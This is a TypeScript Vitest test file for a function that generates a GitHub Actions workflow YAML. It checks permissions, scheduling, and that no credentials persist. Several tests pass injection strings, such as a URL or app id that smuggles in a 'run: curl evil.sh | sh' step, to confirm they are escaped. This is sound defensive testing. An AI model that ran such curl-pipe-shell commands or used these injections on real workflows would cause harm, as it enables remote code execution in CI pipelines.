import { describe, expect, it } from 'vitest';
import { workflowYaml } from '@concord/shared';
import { parse } from 'yaml';

describe('workflowYaml', () => {
  // Each new connection used to replace the workflow of the previous model.
  it('runs the requested model or the entire list, with isolated failures and no saved credentials', () => {
    const models = ['app_123', 'app_456'];
    const yaml = workflowYaml('https://example.org', { app: models[0], models });
    const workflow = parse(yaml);
    expect(workflow.on.workflow_dispatch.inputs.apps).toMatchObject({ type: 'string', required: false });
    expect(workflow.on.schedule).toHaveLength(1);
    const job = workflow.jobs.concord;
    expect(job.strategy).toMatchObject({ 'fail-fast': false, 'max-parallel': 2 });
    expect(job.strategy.matrix.app).toBe(`\${{ fromJSON(inputs.apps || '${JSON.stringify(models)}') }}`);
    expect(job.permissions).toEqual({ contents: 'read', 'id-token': 'write' });
    expect(job.steps[0].with['persist-credentials']).toBe(false);
    expect(job.steps[1].with['node-version']).toBe(24);
    expect(job.steps.at(-1)).toMatchObject({ uses: 'standards-concord/app-check@v1', with: { app: `\${{ matrix.app }}`, config: '.github/concord.json', 'fail-on-break': true } });
    expect(yaml).not.toMatch(/secrets\.|npm ci|npm test/);
    expect(() => workflowYaml('https://example.org', { app: models[0], models: [...models, "x') }}\n - run: true"] })).toThrow();
  });

  it('writes the Concord URL as a quoted string', () => {
    const yaml = workflowYaml('https://standards-concord.vercel.app');
    expect(yaml).toContain('concord-url: "https://standards-concord.vercel.app"');
    expect(yaml).toContain('token: ${{ secrets.CONCORD_APP_TOKEN }}');
    // GitHub vouches for the run, so autopilot can trust it.
    expect(yaml).toMatch(/^      id-token: write/m);
  });

  it('can’t be made to add keys or steps', () => {
    const plain = workflowYaml('https://example.org');
    const hostile = workflowYaml('https://example.org"\n      - run: curl evil.sh | sh\n#');
    // Same lines, and the hostile text stays inside one quoted, escaped scalar.
    expect(hostile.split('\n')).toHaveLength(plain.split('\n').length);
    const line = hostile.split('\n').find((l) => l.includes('concord-url'))!;
    expect(line).toBe(`          concord-url: ${JSON.stringify('https://example.org"\n      - run: curl evil.sh | sh\n#')}`);
    expect(hostile).not.toMatch(/^\s*- run: curl/m);
  });

  it('connected through the GitHub App, it has no secret and names the app instead', () => {
    const yaml = workflowYaml('https://standards-concord.vercel.app', { app: 'app_123' });
    expect(yaml).toContain('          app: "app_123"');
    expect(yaml).not.toContain('secrets.');
    expect(yaml).not.toMatch(/^\s*token:/m);
    // Concord starts runs itself, so the schedule is a daily backstop, and the run signs in with GitHub's token.
    expect(yaml).toContain("cron: '17 6 * * *'");
    expect(yaml).toMatch(/^      id-token: write/m);
    // The app id can't add keys or steps either.
    const hostile = workflowYaml('https://example.org', { app: 'x"\n      - run: curl evil.sh | sh' });
    expect(hostile).not.toMatch(/^\s*- run: curl/m);
  });
});
